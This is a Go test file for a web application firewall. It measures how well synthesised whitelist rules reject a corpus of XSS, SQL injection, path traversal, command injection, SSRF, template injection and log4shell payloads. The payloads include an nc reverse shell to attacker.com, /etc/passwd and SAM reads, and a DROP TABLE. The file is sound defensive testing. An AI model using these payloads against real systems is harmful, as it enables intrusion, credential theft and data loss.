// Package adversarial measures how well the synthesised whitelist blocks
// common WAF-bypass payloads. The protocol is:
//
//  1. Build EndpointProfiles from legitimate values for a small fixture API.
//  2. Run both inference engines (lattice + rpni) over the profiles.
//  3. Compile the resulting rules via coverage.Compile.
//  4. Inject canonical attack payloads (XSS / SQLi / path traversal /
//     command injection / SSRF / template injection / log4shell) into
//     parameter values and measure rejection rate.
//
// The rejection rate is the "WAF protection rate" the evaluation chapter
// reports against. A whitelist that rejects 100% of these payloads while
// staying within ~50% accept-rate on legitimate holdout traffic is the
// engineering tradeoff wafcurs commits to.
package adversarial_test

import (
	"context"
	"testing"

	"github.com/walrus/wafcurs/internal/application/coverage"
	"github.com/walrus/wafcurs/internal/domain/model"
	"github.com/walrus/wafcurs/internal/domain/port"
	"github.com/walrus/wafcurs/internal/infrastructure/inference"
	"github.com/walrus/wafcurs/internal/infrastructure/inference/rpni"
)

// payloadCorpus is the canonical bypass list. Categories chosen for breadth,
// not depth — each represents a class of attack the WAF must reject.
var payloadCorpus = map[string][]string{
	"xss": {
		`<script>alert(1)</script>`,
		`<img src=x onerror=alert(1)>`,
		`javascript:alert(document.cookie)`,
		`"><svg/onload=alert(1)>`,
		`<iframe src="javascript:alert(1)"></iframe>`,
	},
	"sqli": {
		`' OR '1'='1`,
		`1'; DROP TABLE users--`,
		`' UNION SELECT NULL,NULL,NULL--`,
		`admin'--`,
		`1' AND SLEEP(5)--`,
	},
	"traversal": {
		`../../etc/passwd`,
		`..\..\windows\system32\config\sam`,
		`%2e%2e%2fetc%2fpasswd`,
		`....//....//etc/passwd`,
	},
	"cmdi": {
		`; cat /etc/passwd`,
		`| nc attacker.com 4444 -e /bin/sh`,
		`$(whoami)`,
		"`id`",
		`& ping -c 1 attacker.com`,
	},
	"ssrf": {
		`http://169.254.169.254/latest/meta-data/`,
		`file:///etc/passwd`,
		`gopher://127.0.0.1:6379/_FLUSHALL`,
	},
	"template": {
		`{{7*7}}`,
		`${7*7}`,
		`<%= 7*7 %>`,
		`#{7*7}`,
	},
	"log4shell": {
		`${jndi:ldap://attacker.com/x}`,
		`${${::-j}ndi:ldap://x.y/z}`,
	},
}

// trainingFixture seeds a profile for `GET /search?q=<term>&page=<n>` with
// realistic values: short alphanumeric search terms and pure-digit pages.
// The synthesised whitelist should accept these and reject every entry in
// payloadCorpus.
func trainingFixture() *model.EndpointProfile {
	prof := model.NewEndpointProfile(model.EndpointKey{Method: "GET", Endpoint: "/search"})
	queries := []string{"book", "chair", "pen", "lamp", "desk", "mug", "bag", "shoes", "phone", "watch"}
	pages := []string{"1", "2", "3", "4", "5", "10", "25", "50"}
	for _, q := range queries {
		for _, p := range pages {
			prof.Observe(&model.ParsedRequest{
				Method:   "GET",
				Endpoint: "/search",
				RawPath:  "/search",
				Parameters: []model.Parameter{
					{Name: "q", Value: q, Source: model.ParamQuery},
					{Name: "page", Value: p, Source: model.ParamQuery},
				},
			})
		}
	}
	return prof
}

// runEngine returns the protection rate (fraction of payloads rejected) and
// a per-category breakdown.
func runEngine(t *testing.T, engine port.InferenceEngine) (rate float64, per map[string]float64) {
	t.Helper()
	prof := trainingFixture()
	rules, err := engine.Infer(context.Background(), prof)
	if err != nil {
		t.Fatalf("Infer: %v", err)
	}
	m, err := coverage.Compile([]*model.EndpointRules{rules})
	if err != nil {
		t.Fatalf("compile: %v", err)
	}

	total, rejected := 0, 0
	per = map[string]float64{}
	for cat, payloads := range payloadCorpus {
		catRej := 0
		for _, payload := range payloads {
			// Inject the payload into BOTH parameters in turn. A request
			// is "blocked" if either injection point is rejected.
			anyBlocked := false
			for _, target := range []string{"q", "page"} {
				req := &model.ParsedRequest{
					Method:   "GET",
					Endpoint: "/search",
					RawPath:  "/search",
					Parameters: []model.Parameter{
						{Name: "q", Value: "book", Source: model.ParamQuery},
						{Name: "page", Value: "1", Source: model.ParamQuery},
					},
				}
				for i := range req.Parameters {
					if req.Parameters[i].Name == target {
						req.Parameters[i].Value = payload
					}
				}
				if ok, _ := m.Match(req); !ok {
					anyBlocked = true
					break
				}
			}
			total++
			if anyBlocked {
				rejected++
				catRej++
			}
		}
		per[cat] = float64(catRej) / float64(len(payloads))
	}
	if total == 0 {
		return 0, per
	}
	return float64(rejected) / float64(total), per
}

func TestAdversarialLatticeBlocksAll(t *testing.T) {
	rate, per := runEngine(t, inference.New())
	t.Logf("lattice protection rate: %.1f%%", rate*100)
	for cat, r := range per {
		t.Logf("  %-10s %.1f%%", cat, r*100)
	}
	if rate < 1.0 {
		t.Errorf("lattice engine let through %d/%d payloads", int((1-rate)*float64(sumPayloads())), sumPayloads())
	}
}

func TestAdversarialRPNIBlocksAll(t *testing.T) {
	rate, per := runEngine(t, rpni.New())
	t.Logf("rpni protection rate: %.1f%%", rate*100)
	for cat, r := range per {
		t.Logf("  %-10s %.1f%%", cat, r*100)
	}
	if rate < 1.0 {
		t.Errorf("rpni engine let through %d/%d payloads", int((1-rate)*float64(sumPayloads())), sumPayloads())
	}
}

// TestAdversarialLegitimateStillAccepted is the dual: every observed-style
// legitimate request must still pass after the whitelist is in place. A
// 100%-rejecting WAF that also rejects all legitimate traffic is useless;
// this test pins the FP side of the tradeoff.
func TestAdversarialLegitimateStillAccepted(t *testing.T) {
	prof := trainingFixture()
	rules, err := inference.New().Infer(context.Background(), prof)
	if err != nil {
		t.Fatal(err)
	}
	m, err := coverage.Compile([]*model.EndpointRules{rules})
	if err != nil {
		t.Fatal(err)
	}
	legit := []model.ParsedRequest{
		{Method: "GET", Endpoint: "/search", RawPath: "/search", Parameters: []model.Parameter{
			{Name: "q", Value: "book", Source: model.ParamQuery},
			{Name: "page", Value: "1", Source: model.ParamQuery},
		}},
		{Method: "GET", Endpoint: "/search", RawPath: "/search", Parameters: []model.Parameter{
			{Name: "q", Value: "phone", Source: model.ParamQuery},
			{Name: "page", Value: "50", Source: model.ParamQuery},
		}},
	}
	for i := range legit {
		if ok, cause := m.Match(&legit[i]); !ok {
			t.Errorf("legitimate request %d rejected: %s", i, cause)
		}
	}
}

func sumPayloads() int {
	n := 0
	for _, ps := range payloadCorpus {
		n += len(ps)
	}
	return n
}
